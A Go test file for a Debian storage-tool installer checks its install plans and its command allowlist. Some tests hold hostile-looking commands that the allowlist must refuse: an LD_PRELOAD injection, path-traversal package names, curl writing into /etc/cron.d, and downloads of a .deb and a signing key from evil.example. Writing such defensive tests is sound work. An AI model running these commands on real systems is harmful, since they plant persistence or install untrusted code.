package tools

import (
	"context"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"packrat/internal/config"
	"packrat/internal/inventory"
	"packrat/internal/platform"
	"packrat/internal/sys"
)

var debian13 = platform.Info{ID: "debian", Family: platform.FamilyDebian, VersionID: "13", Codename: "trixie", Supported: true}

const debKernel = "6.12.121+deb13-amd64"

func debianRig(t *testing.T) (*Manager, *sys.Fake) {
	t.Helper()
	m, f := rig(t)
	m.Platform = debian13
	f.Files["/proc/sys/kernel/osrelease"] = "osrelease-debian.txt"
	f.Files["/etc/apt/sources.list.d/debian.sources"] = "debian-main.sources"
	f.Globs = map[string][]string{"/etc/apt/sources.list.d/*.sources": {"/etc/apt/sources.list.d/debian.sources"}}
	return m, f
}

func unitAllowed(c []string) error {
	args := sys.JobUnitArgs(sys.JobUnit(1, "diska"), "Packrat job 1: x", c)
	return sys.AllowedWrite("systemd-run", args)
}

// Phase 8: every step Debian's Storage tools run is allowed, and lookalikes
// aren't.
func TestDebianStepsAreAllowed(t *testing.T) {
	for _, c := range catalog {
		steps := debian13.ToolSteps(c.key, debKernel)
		if steps == nil {
			t.Errorf("%s: no Debian steps", c.key)
		}
		for _, s := range steps {
			if err := unitAllowed(s); err != nil {
				t.Errorf("%s: %v: %v", c.key, s, err)
			}
		}
	}
	for _, k := range []string{"snapraid", "mergerfs"} {
		for _, v := range []string{"15.3", platform.SnapRAIDBridgeVersion} {
			for _, down := range []bool{false, true} {
				for _, s := range debian13.ToolVersionSteps(k, v, down) {
					if err := unitAllowed(s); err != nil {
						t.Errorf("%s %s: %v: %v", k, v, s, err)
					}
				}
			}
		}
	}
	if err := unitAllowed([]string{"snapraid", "-c", "/etc/snapraid.conf", "sync"}); err != nil {
		t.Errorf("the bridge's sync: %v", err)
	}
	snap := platform.SnapRAIDDebURL("15.2")
	for _, c := range [][]string{
		platform.AptInstall("nginx"), platform.AptInstall("linux-headers-../../x"), platform.AptInstall("linux-headers-evil"), {"apt-get", "remove", "-y", "zfs-dkms"},
		{"env", "LD_PRELOAD=/tmp/x.so", "apt-get", "install", "-y", "mdadm"},
		platform.AptInstall("/tmp/snapraid_15.2-1_amd64.deb"), platform.AptInstall("--allow-downgrades", "/var/lib/packrat/tools/evil_1-1_amd64.deb"),
		{"curl", "-fsSL", "--proto", "=https", "--create-dirs", "-o", "/etc/cron.d/x", snap},
		{"curl", "-fsSL", "--proto", "=https", "--create-dirs", "-o", "/var/lib/packrat/tools/snapraid_15.2-1_amd64.deb", "https://evil.example/snapraid_15.2-1_amd64.deb"},
		{"curl", "-fsSL", "--create-dirs", "-o", "/var/lib/packrat/tools/snapraid_15.2-1_amd64.deb", snap},
		{"curl", "-fsSL", "--proto", "=https", "--create-dirs", "-o", "/var/lib/packrat/tools/snapraid_15.1-1_amd64.deb", snap},
	} {
		if unitAllowed(c) == nil {
			t.Errorf("%v allowed", c)
		}
	}
	// the same names on both sides of the allowlist
	if sys.ToolDebDir != platform.ToolDir || sys.DebianContribFile != platform.DebianContribFile {
		t.Error("sys and platform disagree on the tools folder or the contrib file")
	}
	if err := sys.AllowedFile(platform.DebianContribFile); err != nil {
		t.Error(err)
	}
	// shares' packages install the same way (env DEBIAN_FRONTEND=noninteractive)
	if c := debian13.InstallCmd("samba"); sys.AllowedWrite(c[0], c[1:]) != nil {
		t.Errorf("%v refused", c)
	}
}

// OpenZFS is in contrib: Packrat adds a sources file for it only when the
// system's sources don't use contrib already.
func TestDebianZFSAddsContrib(t *testing.T) {
	m, f := debianRig(t)
	f.Missing = map[string]bool{"zpool": true}
	pl, err := m.Plan(context.Background(), Request{Install: []string{"zfs"}})
	if err != nil {
		t.Fatal(err)
	}
	all := strings.Join(pl.Commands, "\n")
	if !strings.HasPrefix(all, "+ "+platform.DebianContribFile+"\n  # Debian's contrib component") || !strings.Contains(all, "Suites: trixie trixie-updates") ||
		!strings.Contains(all, "apt-get install -y linux-headers-"+debKernel+" linux-headers-amd64") || !strings.Contains(all, "apt-get install -y zfs-dkms zfsutils-linux") {
		t.Errorf("commands:\n%s", all)
	}
	if strings.Count(all, "apt-get update") != 1 {
		t.Errorf("apt-get update more than once:\n%s", all)
	}
	f.Files["/etc/apt/sources.list.d/debian.sources"] = "debian-contrib.sources"
	pl, _ = m.Plan(context.Background(), Request{Install: []string{"zfs"}})
	if strings.Contains(strings.Join(pl.Commands, "\n"), platform.DebianContribFile) {
		t.Error("contrib added though the sources have it")
	}
}

// Debian's ledmon brings openipmi, whose service fails without a BMC: it's
// turned off, but only when there surely is none and it wasn't here before.
func TestDebianLedmonWithoutBMC(t *testing.T) {
	const dmi, off = "/sys/firmware/dmi/entries/", "systemctl disable openipmi"
	for name, c := range map[string]struct {
		there []string
		el    bool
		want  bool
	}{
		"no BMC":           {there: []string{dmi + "1-0"}, want: true},
		"a BMC":            {there: []string{dmi + "1-0", dmi + "38-0"}},
		"a BMC in ACPI":    {there: []string{dmi + "1-0", "/sys/firmware/acpi/tables/SPMI"}},
		"no tables":        {},
		"openipmi already": {there: []string{dmi + "1-0", "/etc/init.d/openipmi"}},
		"EL10":             {there: []string{dmi + "1-0"}, el: true},
	} {
		m, f := debianRig(t)
		if c.el {
			m, f = rig(t)
		}
		f.Missing = map[string]bool{"ledctl": true}
		f.ModTimes = map[string]time.Time{}
		for _, p := range c.there {
			f.ModTimes[p] = time.Unix(1, 0)
		}
		pl, err := m.Plan(context.Background(), Request{Install: []string{"ledmon"}})
		if err != nil {
			t.Fatal(name, err)
		}
		last := pl.Commands[len(pl.Commands)-1]
		if got := last == off; got != c.want || strings.Contains(strings.Join(pl.Notes, " "), "openipmi") != c.want {
			t.Errorf("%s: commands %q, notes %q", name, pl.Commands, pl.Notes)
		}
	}
	if err := unitAllowed(strings.Fields(off)); err != nil {
		t.Error(err)
	}
	for _, c := range []string{"systemctl disable ssh", "systemctl enable openipmi", "systemctl disable openipmi ssh"} {
		if unitAllowed(strings.Fields(c)) == nil {
			t.Errorf("%s allowed", c)
		}
	}
}

// SnapRAID 12.x wrote a content file 15.x can't read (owner 2026-12-07):
// upgrading runs 14.x and a sync first; without an array there's nothing
// to rewrite.
func TestSnapRAIDBridge(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/repos/amadvance/snapraid/releases/latest":
			w.Write([]byte(`{"prerelease":false,"assets":[{"name":"snapraid-15.2-1.x86_64.rpm"},{"name":"snapraid_15.2-1_amd64.deb"}]}`))
		case "/repos/trapexit/mergerfs/releases/latest":
			w.Write([]byte(`{"prerelease":false,"assets":[{"name":"mergerfs-2.42.0-1.el10.x86_64.rpm"},{"name":"mergerfs_2.42.0.debian-bookworm_amd64.deb"},{"name":"mergerfs_2.42.0.debian-trixie_amd64.deb"}]}`))
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	for _, debian := range []bool{true, false} {
		var m *Manager
		var f *sys.Fake
		if debian {
			m, f = debianRig(t)
		} else {
			m, f = rig(t)
		}
		m.UpstreamAPI = srv.URL
		delete(f.Missing, "snapraid")
		f.Commands["snapraid --version"] = "snapraid-12-version.txt"
		f.Files["/etc/snapraid.conf"] = "snapraid-array.conf"
		if _, err := m.Jobs.SnapRAIDBridge(context.Background(), "/etc/snapraid.conf"); err == nil {
			t.Fatal("unidentified array allowed")
		}
		m.Jobs.Inventory = func(context.Context) (*inventory.Inventory, error) {
			return &inventory.Inventory{Pools: []inventory.Pool{{ID: "snapraid-media", Engine: "snapraid", Name: "media", Imported: true, Members: []inventory.Member{{Disk: "sda", Role: "data"}, {Disk: "sdb", Role: "parity"}}}}}, nil
		}
		if err := m.Jobs.Config.SavePool(config.ManagedPool{ID: "snapraid-media", Engine: "snapraid", Name: "media", Maintenance: "packrat", Disks: []config.PoolDisk{{Dir: "/mnt/data/disk1", UUID: "data"}, {Dir: "/mnt/parity/1-parity", UUID: "parity"}}}); err != nil {
			t.Fatal(err)
		}
		f.Commands["findmnt -rn -o TARGET,SOURCE,UUID"] = "bridge-mounts.txt"
		var sr, mg Tool
		for _, x := range m.List(context.Background()).Tools {
			switch x.Key {
			case "snapraid":
				sr = x
			case "mergerfs":
				mg = x
			}
		}
		if !sr.Newer || sr.Latest != "15.2" || mg.Latest != "2.42.0" {
			t.Fatalf("debian=%v: snapraid %+v, mergerfs %+v", debian, sr, mg)
		}
		pl, err := m.Plan(context.Background(), Request{Install: []string{"snapraid"}, Latest: []string{"snapraid"}})
		if err != nil {
			t.Fatal(err)
		}
		all := strings.Join(pl.Commands, "\n")
		bridge := strings.Index(all, platform.SnapRAIDBridgeVersion)
		sync := strings.Index(all, "snapraid -c /etc/snapraid.conf --gui")
		if diff := strings.Index(all, "snapraid -c /etc/snapraid.conf diff"); diff < bridge || diff >= sync {
			t.Fatal(all)
		}
		final := strings.LastIndex(all, "15.2")
		if bridge < 0 || sync < bridge || final < sync || !strings.Contains(strings.Join(pl.Warnings, " "), "SnapRAID 12.4 wrote") {
			t.Errorf("debian=%v: commands:\n%s\nwarnings: %v", debian, all, pl.Warnings)
		}
		for _, s := range pl.steps {
			if s.Kind == "unit" && unitAllowed(s.Cmd) != nil {
				t.Errorf("debian=%v: %v refused", debian, s.Cmd)
			}
		}
		delete(f.Files, "/etc/snapraid.conf") // no array: straight to 15.2
		pl, _ = m.Plan(context.Background(), Request{Install: []string{"snapraid"}, Latest: []string{"snapraid"}})
		if strings.Contains(strings.Join(pl.Commands, "\n"), platform.SnapRAIDBridgeVersion) {
			t.Errorf("debian=%v: bridge without an array", debian)
		}
	}
}

// Debian's SnapRAID 12.4 prints "vnone" for its version: Packrat asks dpkg,
// so the bridge still applies.
func TestSnapRAIDVersionFromPackage(t *testing.T) {
	m, f := debianRig(t)
	delete(f.Missing, "snapraid")
	f.Commands["snapraid --version"] = "snapraid-vnone-version.txt"
	f.Commands["dpkg-query -W -f=${Version} snapraid"] = "dpkg-snapraid-12.txt"
	f.Files["/etc/snapraid.conf"] = "snapraid-array.conf"
	for _, x := range m.List(context.Background()).Tools {
		if x.Key != "snapraid" {
			continue
		}
		if x.Version != "SnapRAID 12.4 (version from its package)" {
			t.Errorf("version = %q", x.Version)
		}
		if bridge, conf := m.snapraidBridge(x); !bridge || conf != "/etc/snapraid.conf" {
			t.Errorf("bridge = %v %q", bridge, conf)
		}
	}
	if err := sys.Allowed("dpkg-query", []string{"-W", "-f=${Version}", "snapraid"}); err != nil {
		t.Error(err)
	}
}

// Docker CE on Debian (owner 2026-12-07): its key and repository come
// before apt's first update, and only when the sources don't have it.
func TestDebianDockerCE(t *testing.T) {
	m, f := debianRig(t)
	f.Missing = map[string]bool{"docker": true, "zpool": true}
	pl, err := m.Plan(context.Background(), Request{Install: []string{"zfs", "docker"}})
	if err != nil {
		t.Fatal(err)
	}
	all := strings.Join(pl.Commands, "\n")
	key := strings.Index(all, strings.Join(platform.DockerKeyCmd, " "))
	src := strings.Index(all, "+ "+platform.DockerSourcesFile)
	contrib := strings.Index(all, "+ "+platform.DebianContribFile)
	update := strings.Index(all, "apt-get update")
	if key < 0 || src < 0 || contrib < 0 || update < key || update < src || update < contrib ||
		!strings.Contains(all, "apt-get install -y docker-ce docker-ce-cli containerd.io docker-compose-plugin") || strings.Count(all, "apt-get update") != 1 {
		t.Errorf("commands:\n%s", all)
	}
	if !strings.Contains(all, "Suites: trixie\n  Components: stable") {
		t.Errorf("sources:\n%s", all)
	}
	for _, s := range pl.steps {
		if s.Kind == "unit" && unitAllowed(s.Cmd) != nil {
			t.Errorf("%v refused", s.Cmd)
		}
		if s.Kind == "file" && sys.AllowedFile(s.Dir) != nil {
			t.Errorf("file %s refused", s.Dir)
		}
	}
	// Docker's own instructions added it already: left alone
	f.Files["/etc/apt/sources.list.d/docker.list"] = "docker.list"
	f.Globs["/etc/apt/sources.list.d/*.list"] = []string{"/etc/apt/sources.list.d/docker.list"}
	pl, _ = m.Plan(context.Background(), Request{Install: []string{"docker"}})
	if all = strings.Join(pl.Commands, "\n"); strings.Contains(all, platform.DockerSourcesFile) || strings.Contains(all, platform.DockerKeyFile) {
		t.Errorf("repository added twice:\n%s", all)
	}
	if sys.DockerKeyFile != platform.DockerKeyFile || sys.DockerSourcesFile != platform.DockerSourcesFile {
		t.Error("sys and platform disagree on Docker's files")
	}
	if unitAllowed([]string{"curl", "-fsSL", "--proto", "=https", "--create-dirs", "-o", platform.DockerKeyFile, "https://evil.example/gpg"}) == nil {
		t.Error("a key from elsewhere was allowed")
	}
}

// A minimal Debian has no curl: the plan installs it (and the CA
// certificates) before the first download, with the system's own lists.
func TestDebianInstallsCurlFirst(t *testing.T) {
	m, f := debianRig(t)
	f.Missing = map[string]bool{"docker": true, "snapraid": true, "curl": true}
	pl, err := m.Plan(context.Background(), Request{Install: []string{"docker", "snapraid"}})
	if err != nil {
		t.Fatal(err)
	}
	if len(pl.steps) < 3 || !strings.HasSuffix(pl.Commands[0], "apt-get update") || !strings.HasSuffix(pl.Commands[1], "apt-get install -y curl ca-certificates") || pl.steps[2].Cmd[0] != "curl" {
		t.Errorf("commands:\n%s", strings.Join(pl.Commands, "\n"))
	}
	if !strings.Contains(strings.Join(pl.Notes, " "), "curl isn't installed: Packrat installs it (with ca-certificates) first, to download Docker's signing key, snapraid_") {
		t.Errorf("notes: %q", pl.Notes)
	}
	for _, s := range pl.steps {
		if s.Kind == "unit" && unitAllowed(s.Cmd) != nil {
			t.Errorf("%v refused", s.Cmd)
		}
	}
	if _, err := f.Run(context.Background(), "curl", "--version"); err != nil && !sys.IsNotInstalled(err) {
		if _, ok := err.(*sys.ErrNotAllowed); ok {
			t.Error("curl --version refused")
		}
	}
	// curl there: no extra steps
	delete(f.Missing, "curl")
	f.Commands["curl --version"] = ""
	pl, _ = m.Plan(context.Background(), Request{Install: []string{"docker"}})
	if strings.Contains(strings.Join(pl.Commands, "\n"), "install -y curl") {
		t.Errorf("curl installed twice:\n%s", strings.Join(pl.Commands, "\n"))
	}
	// EL: never
	m.Platform = platform.Info{ID: "almalinux", Family: platform.FamilyEL, VersionID: "10", Supported: true}
	f.Missing["curl"] = true
	if pl, err = m.Plan(context.Background(), Request{Install: []string{"snapraid"}}); err == nil && strings.Contains(strings.Join(pl.Commands, "\n"), "curl") {
		t.Errorf("EL:\n%s", strings.Join(pl.Commands, "\n"))
	}
}

// A Debian kernel's flavor names its headers metapackage; one Packrat
// doesn't know isn't installed.
func TestDebianKernelFlavor(t *testing.T) {
	for k, want := range map[string]string{"6.12.118+deb13-amd64": "amd64", "6.12.118+deb13-cloud-amd64": "cloud-amd64", "6.12.118+deb13-rt-arm64": "rt-arm64",
		"6.12.0-264.30.1.el10_3.x86_64": "", "6.12.118+deb13-evil": ""} {
		if got := sys.DebianKernelFlavor(k); got != want {
			t.Errorf("%s: %q, want %q", k, got, want)
		}
	}
	if steps := debian13.ToolSteps("zfs", "6.12.118+deb13-cloud-amd64"); !strings.Contains(strings.Join(steps[1], " "), "linux-headers-6.12.118+deb13-cloud-amd64 linux-headers-cloud-amd64") {
		t.Errorf("cloud kernel: %v", steps)
	}
}

// OpenZFS installed without the headers metapackage (as Packrat before
// v0.18 installed it, found on a fresh Debian 13): incomplete, because a
// new kernel never gets its ZFS module; installing again adds it.
func TestDebianZFSWithoutHeadersMetaIsIncomplete(t *testing.T) {
	m, f := debianRig(t)
	meta := strings.Join(sys.HeadersMetaCmd("amd64"), " ")
	f.Commands[meta] = "empty"
	if f.Exit == nil {
		f.Exit = map[string]int{}
	}
	f.Exit[meta] = 1 // dpkg-query: no packages found
	zfs := toolIn(m.List(context.Background()), "zfs")
	if zfs.Installed || !strings.Contains(zfs.Missing, "linux-headers-amd64 isn't installed") {
		t.Errorf("without the metapackage: %+v", zfs)
	}
	if err := sys.Allowed("dpkg-query", sys.HeadersMetaCmd("amd64")[1:]); err != nil {
		t.Errorf("the check is refused: %v", err)
	}
	f.Commands[meta] = "dpkg-installed.txt"
	delete(f.Exit, meta)
	if z := toolIn(m.List(context.Background()), "zfs"); !z.Installed {
		t.Errorf("with it: %+v", z)
	}
}

func toolIn(v *View, key string) Tool {
	for _, t := range v.Tools {
		if t.Key == key {
			return t
		}
	}
	return Tool{}
}
